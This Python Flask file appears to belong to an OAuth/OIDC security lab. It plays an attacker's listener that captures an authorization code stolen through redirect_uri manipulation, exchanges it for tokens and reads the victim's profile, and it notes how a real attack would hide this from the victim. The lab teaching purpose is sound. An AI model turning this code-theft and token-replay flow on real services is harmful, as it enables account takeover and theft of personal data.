"""
Attacker listener for the OAuth/OIDC lab.

This is NOT part of the real system under test -- it plays the role of a
server controlled by an attacker, used to receive things that should never
reach them (a stolen authorization code) and to show the impact of stealing
them (trading the code for tokens).

Routes are loaded from lab_settings.json.

LAB USE ONLY. Never point redirect_uri tricks at a real, third-party service.
"""
import argparse
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

import requests
from flask import Flask, request, url_for

import config
from ui import render_page

app = Flask(__name__)
ROLE = config.APP_NAMES["attacker"]

captured = {"code": None, "source": None}


@app.route(config.ROUTES["attacker"]["home"])
def index():
    body = """<h2>Attacker listener</h2>
    {% if code %}
      <p>Captured authorization code (stolen via {{ capture_source }}):</p>
      <pre>{{ code }}</pre>
      <p><a class="btn" href="{{ url_for('exchange') }}">Trade this code for tokens</a></p>
    {% else %}
      <p>Nothing captured yet. Waiting for a victim to be redirected here.</p>
    {% endif %}"""
    return render_page(ROLE, "Attacker", body, code=captured["code"],
                       capture_source=captured["source"])


@app.route(config.ROUTES["attacker"]["collect"])
def collect():
    """Attack 1: this is the URL the victim's browser lands on after the AS
    redirects here instead of to the client's configured callback."""
    code = request.args.get("code")
    if code:
        captured["code"] = code
        captured["source"] = "redirect_uri manipulation"
    body = """<h2>Thanks for visiting!</h2>
    <p>(In a real attack this page would show the victim something harmless,
    like a 404 or a redirect onward, so they never notice. We show the
    captured code here for the demo instead.)</p>
    <pre>code = {{ code }}</pre>
    <p><a class="btn" href="{{ url_for('exchange') }}">Trade this code for tokens</a></p>"""
    return render_page(ROLE, "Collected", body, code=code)


@app.route(config.ROUTES["attacker"]["exchange"])
def exchange():
    """Shows the impact: the attacker uses the stolen code to get an access
    token and an ID token, then reads the victim's profile.

    NOTE ON REALISM: exchanging a code requires the client_secret. A real
    public client (SPA / mobile app) has no secret, which is exactly why
    PKCE (Attack 3) is required for them. Here we use the client_secret
    only to demonstrate the consequence of the redirect_uri bug; the report
    should explain this nuance.
    """
    if not captured["code"]:
        return render_page(ROLE, "No code", "<h2>No code captured yet.</h2><a href=\"{{ url_for('index') }}\">Back</a>")

    resp = requests.post(config.endpoint("auth", "token"), data={
        "grant_type": "authorization_code",
        "code": captured["code"],
        "redirect_uri": request.args.get("redirect_uri") or config.endpoint("attacker", "collect"),
        "client_id": config.CLIENT_ID,
        "client_secret": config.CLIENT_SECRET,
    }, timeout=config.HTTP_TIMEOUT)
    if resp.status_code != 200:
        body = """<h2>Exchange failed (attack blocked)</h2><pre>{{ detail }}</pre>
        <a href="{{ url_for('index') }}">Back</a>"""
        return render_page(ROLE, "Blocked", body, detail=resp.text)

    tokens = resp.json()
    profile = requests.get(
        config.endpoint("auth", "userinfo"),
        headers={"Authorization": f"Bearer {tokens['access_token']}"},
        timeout=config.HTTP_TIMEOUT,
    ).json()
    body = """<h2>Attack succeeded</h2>
    <p>Stolen access token was accepted and returned the victim's profile:</p>
    <pre>{{ profile }}</pre>"""
    return render_page(ROLE, "Success", body, profile=profile)


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="OAuth/OIDC lab: attacker listener")
    parser.add_argument("--mode", choices=config.MODES, help="overrides LAB_MODE (cosmetic here)")
    args = parser.parse_args()
    if args.mode:
        config.set_mode(args.mode)
    print(f"[ATTACKER] {config.ATTACKER_URL}")
    app.run(host=config.BIND_HOST, port=config.ATTACKER_PORT, debug=False)